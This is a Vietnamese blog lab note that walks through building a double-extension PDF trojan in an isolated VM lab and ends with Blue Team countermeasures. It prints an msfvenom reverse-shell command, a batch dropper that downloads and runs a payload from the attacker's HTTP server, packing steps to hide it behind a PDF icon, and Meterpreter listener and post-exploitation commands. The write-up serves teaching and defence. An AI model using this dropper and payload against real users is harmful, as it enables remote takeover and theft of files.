---
title: "Lab Note: Simulating a Masqueraded PDF Trojan Dropper & Defensive Controls"
titleVi: "Lab Note: Mô Phỏng Kỹ Thuật Trojan Giả Mạo Tệp PDF & Biện Pháp Phòng Thủ"
description: "Hands-on isolated lab walkthrough demonstrating double-extension PDF masquerading with msfvenom, a PowerShell stager dropper, and practical Blue Team countermeasures."
descriptionVi: "Ghi chép thực hành trong môi trường lab cô lập về kỹ thuật ngụy trang phần mở rộng kép (.pdf.exe) với msfvenom, PowerShell dropper và cách phát hiện, phòng chống."
pubDate: 2026-12-14
lang: vi
category: OFFENSIVE_LAB // SOCIAL_ENG
tags:
  - malware-lab
  - social-engineering
  - metasploit
  - blue-team
draft: false
---

> **Lưu ý phạm vi thực hành:** Toàn bộ thí nghiệm dưới đây được thực hiện trong môi trường máy ảo cô lập (mạng NAT nội bộ `192.168.230.0/24`) nhằm mục đích nghiên cứu cơ chế vận hành của mã độc ngụy trang (*Masquerading* — MITRE ATT&CK `T1036.007`) và xây dựng biện pháp phòng thủ.

---

## 1. Bối cảnh kỹ thuật & Mục tiêu bài Lab

Trong nhiều chiến dịch tấn công phi kỹ thuật (*Social Engineering*), kẻ tấn công thường không nhắm vào lỗ hổng phần mềm phức tạp mà khai thác thói quen tin tưởng tệp văn bản của người dùng — đặc biệt là tệp `.pdf`.

Bằng cách lợi dụng cơ chế mặc định **ẩn phần mở rộng tệp đã biết** trên Windows File Explorer kết hợp với việc thay đổi biểu tượng (*icon*) của tệp thực thi, một tệp mang tên `business_plan.pdf.exe` sẽ hiển thị trước mắt nạn nhân giống hệt một tài liệu `business_plan.pdf` thông thường. Khi nạn nhân nhấp đúp chuột, hệ thống đồng thời:

1. Tải và mở tài liệu PDF thật để tránh gây nghi ngờ.
2. Tải và thực thi ngầm payload kết nối ngược (*Reverse Shell*) về máy chủ kiểm soát của attacker.

---

## 2. Chuẩn bị môi trường Lab

Bài thực hành sử dụng hai máy ảo nằm chung dải mạng nội bộ `192.168.230.0/24`:

| Vai trò | Hệ điều hành | Địa chỉ IP | Thư mục / Ghi chú |
| --- | --- | --- | --- |
| **Attacker (C2 / HTTP Server)** | Kali Linux | `192.168.230.128` | `~/Documents/Lab_Trojan` chứa tệp PDF mồi `business_plan.pdf` |
| **Victim (Target)** | Windows 10 | `192.168.230.129` | Tắt hiển thị phần mở rộng tệp mặc định |

Kiểm tra tệp tài liệu mồi đã sẵn sàng trong thư mục làm việc trên Linux:

![Thư mục Lab_Trojan chứa tài liệu mồi business_plan.pdf](../../assets/blog/lab-trojan-pdf/fig-01.png)

Xác định địa chỉ IP của máy Linux (`eth0: 192.168.230.128/24`):

![Kiểm tra địa chỉ IP trên máy Kali Linux bằng lệnh ip a](../../assets/blog/lab-trojan-pdf/fig-02.png)

Xác định địa chỉ IP của máy Windows (`192.168.230.129`):

![Kiểm tra địa chỉ IP trên máy Windows bằng lệnh ipconfig](../../assets/blog/lab-trojan-pdf/fig-03.png)

Kiểm tra thông mạng hai máy bằng ICMP `ping` (`ttl=128` xác nhận phản hồi từ Windows host, không mất gói tin):

![Ping thành công từ Kali Linux tới Windows victim](../../assets/blog/lab-trojan-pdf/fig-04.png)

---

## 3. Tạo Payload kết nối ngược với `msfvenom`

Tại thư mục `~/Documents/Lab_Trojan` trên máy Kali Linux, khởi tạo tệp thực thi Windows chứa payload Meterpreter Reverse TCP:

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.230.128 LPORT=4444 -f exe > payload.exe
```

**Giải thích tham số:**
- `-p windows/meterpreter/reverse_tcp`: Chọn payload Meterpreter dành cho Windows sử dụng kênh kết nối ngược qua TCP.
- `LHOST=192.168.230.128` & `LPORT=4444`: Địa chỉ IP và cổng lắng nghe trên máy attacker để nhận kết nối trả về.
- `-f exe > payload.exe`: Đóng gói thành tệp thực thi PE (`.exe`). Kết quả sinh ra tệp `payload.exe` dung lượng `7,168 bytes` cùng thư mục với `business_plan.pdf`.

![Kết quả tạo payload.exe bằng msfvenom](../../assets/blog/lab-trojan-pdf/fig-05.png)

> **Vì sao ưu tiên `reverse_tcp` thay vì `bind_tcp`?**  
> Trong thực tế doanh nghiệp, tường lửa (*Firewall*) và NAT thường chặn chặt các kết nối chủ động từ bên ngoài đi vào mạng nội bộ (*inbound*), nhưng lại nới lỏng hơn với các kết nối đi ra (*outbound*) từ máy trạm nhân viên. Cơ chế `reverse_tcp` đảo chiều kết nối — ép máy nạn nhân chủ động gọi ra địa chỉ `LHOST:LPORT` của kẻ tấn công.

---

## 4. Xây dựng Dropper & Ngụy trang phần mở rộng kép

### 4.1. Viết kịch bản Stager (`dropper.bat`)

Trên máy Windows chuẩn bị công cụ đóng gói, tạo tệp kịch bản `dropper.bat` với nội dung sau:

```bat
@echo off
cd %temp%
powershell -Command "Invoke-WebRequest -Uri 'http://192.168.230.128:8080/business_plan.pdf' -OutFile 'business_plan.pdf'"
start business_plan.pdf
powershell -Command "Invoke-WebRequest -Uri 'http://192.168.230.128:8080/payload.exe' -OutFile 'payload.exe'"
start payload.exe
```

Cơ chế hoạt động của kịch bản:
1. `@echo off` và `cd %temp%`: Ẩn thông báo dòng lệnh và chuyển vào thư mục tạm của người dùng (`%TEMP%`) để giảm chú ý.
2. Tải tài liệu mồi `business_plan.pdf` từ HTTP server của attacker (`192.168.230.128:8080`) rồi gọi `start business_plan.pdf` mở ngay tệp PDF thật cho người dùng xem.
3. Ngay sau đó, tải `payload.exe` về cùng thư mục `%TEMP%` và kích hoạt ngầm.

*(Lưu ý: Trên máy Kali Linux tại thư mục `~/Documents/Lab_Trojan`, cần bật sẵn một HTTP server tạm thời trên cổng `8080`, chẳng hạn `python3 -m http.server 8080`, để phục vụ hai yêu cầu tải tệp trên.)*

### 4.2. Đóng gói `.bat` thành `.pdf.exe` ẩn cửa sổ

Sử dụng **Bat To Exe Converter v3.2** để biên dịch `dropper.bat` thành tệp thực thi giả dạng PDF:

- **Icon:** Gắn biểu tượng tài liệu `.ico` của PDF để đánh lừa thị giác.
- **Exe-Format:** Chọn `64-Bit | Windows (Invisible)` để cửa sổ `cmd.exe` không nháy lên màn hình khi nạn nhân bấm mở tệp.
- **Packer:** Bật nén UPX (`Enable UPX compression`).
- **Tên đầu ra:** Đặt là `business_plan.pdf.exe` (*Double Extension*).

![Cấu hình Bat To Exe Converter v3.2 đóng gói dropper.bat thành tệp ẩn cửa sổ kèm icon PDF](../../assets/blog/lab-trojan-pdf/fig-06.png)

Sau khi chuyển đổi xong, đẩy tệp thành phẩm sang máy Linux qua SSH (`scp`) để sẵn sàng phát tán trong kịch bản lab:

```bash
# Trên máy Kali Linux: bật dịch vụ SSH
sudo systemctl start ssh
```

```powershell
# Trên máy Windows: chép tệp sang máy Linux
scp C:\Users\dinhd\Desktop\business_plan.pdf.exe dntd@192.168.230.128:/home/dntd/
```

---

## 5. Thiết lập Listener & Kiểm chứng phiên kết nối

Trở lại terminal tại thư mục làm việc trên Kali Linux, khởi chạy Metasploit Framework (`msfconsole`) và mở trình lắng nghe `multi/handler`:

![Khởi động msfconsole trên Kali Linux](../../assets/blog/lab-trojan-pdf/fig-07.png)

Nhập chuỗi lệnh cấu hình listener:

```text
use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST 192.168.230.128
set LPORT 4444
exploit -j
```

Tham số `-j` giúp chạy handler dưới dạng *background job*, giữ dấu nhắc lệnh sẵn sàng cho việc quản lý nhiều phiên cùng lúc.

![Thiết lập exploit/multi/handler và khởi chạy reverse TCP handler tại cổng 4444](../../assets/blog/lab-trojan-pdf/fig-08.png)

### Giả lập kịch bản & Hậu khai thác

Khi tệp `business_plan.pdf.exe` được gửi qua email giả mạo (ví dụ kịch bản từ quản lý gửi kế hoạch kinh doanh), máy Windows Victim đang tắt tùy chọn hiển thị đuôi tệp nên chỉ hiện tên **`business_plan.pdf`** kèm biểu tượng PDF quen thuộc.

Ngay khi nạn nhân mở tệp:
- Trình đọc PDF mở tài liệu `business_plan.pdf` bình thường, tạo cảm giác an toàn.
- Ở phía attacker, `multi/handler` nhận được phiên Meterpreter kết nối ngược.

Kiểm chứng tương tác trong session vừa mở:

```text
sessions -i 1
sysinfo
pwd
ls
screenshot
download "C:\\path\\to\\target_file" /home/dntd/Documents/Lab_Trojan
```

Các lệnh trên cho phép xác định thông tin hệ điều hành (`sysinfo`), thư mục làm việc hiện tại (`pwd`), liệt kê tệp (`ls`), chụp màn hình (`screenshot`) và trích xuất tệp (`download`) — chứng minh mức độ rủi ro nếu người dùng chạy nhầm tệp thực thi giả mạo.

---

## 6. Dấu hiệu nhận biết & Biện pháp phòng chống

Từ góc độ phòng thủ (*Blue Team*) và quản trị người dùng cuối, kỹ thuật này có thể bị chặn ở nhiều lớp:

1. **Luôn bật hiển thị phần mở rộng tệp (*File name extensions*):**  
   Trong Windows File Explorer → tab **View** → đánh dấu **File name extensions** (trên Windows 11: *View → Show → File name extensions*). Khi bật tùy chọn này, `business_plan.pdf.exe` sẽ hiện rõ đuôi `.exe` thay vì đánh lừa bằng `.pdf`.
2. **Xác minh kỹ nguồn gốc tệp đính kèm & email:**  
   Cảnh giác với email thúc giục mở tài liệu gấp, kiểm tra địa chỉ người gửi thực tế, và tuyệt đối không chạy tệp `.exe`, `.bat`, `.vbs`, `.lnk` được nén hoặc giả danh văn bản.
3. **Giám sát hành vi tiến trình & luồng PowerShell (*Endpoint Detection*):**  
   - Chuỗi hành vi `[ứng dụng bất kỳ] -> powershell.exe -> Invoke-WebRequest -> ghi file vào %TEMP% -> thực thi .exe mới` là dấu hiệu điển hình của *Dropper/Stager*.  
   - Bật **Microsoft Defender Controlled Folder Access / Attack Surface Reduction (ASR)** và theo dõi log Sysmon (`Event ID 1 - Process Creation`, `Event ID 3 - Network Connection`).
4. **Kiểm soát kết nối ra ngoài (*Egress Filtering*) & Nguyên tắc đặc quyền tối thiểu:**  
   Chặn các cổng kết nối outbound bất thường trên firewall (ví dụ `4444/TCP`), áp dụng proxy có kiểm soát cho máy người dùng, và không sử dụng tài khoản quyền Administrator cho công việc văn phòng hằng ngày.
5. **Nguyên tắc an toàn thông tin:**  
   Không có phần mềm, tài liệu hay đường link "miễn phí từ nguồn không rõ" nào an toàn tuyệt đối — luôn kiểm tra chéo tệp nghi ngờ trên môi trường sandbox hoặc VirusTotal trước khi mở.
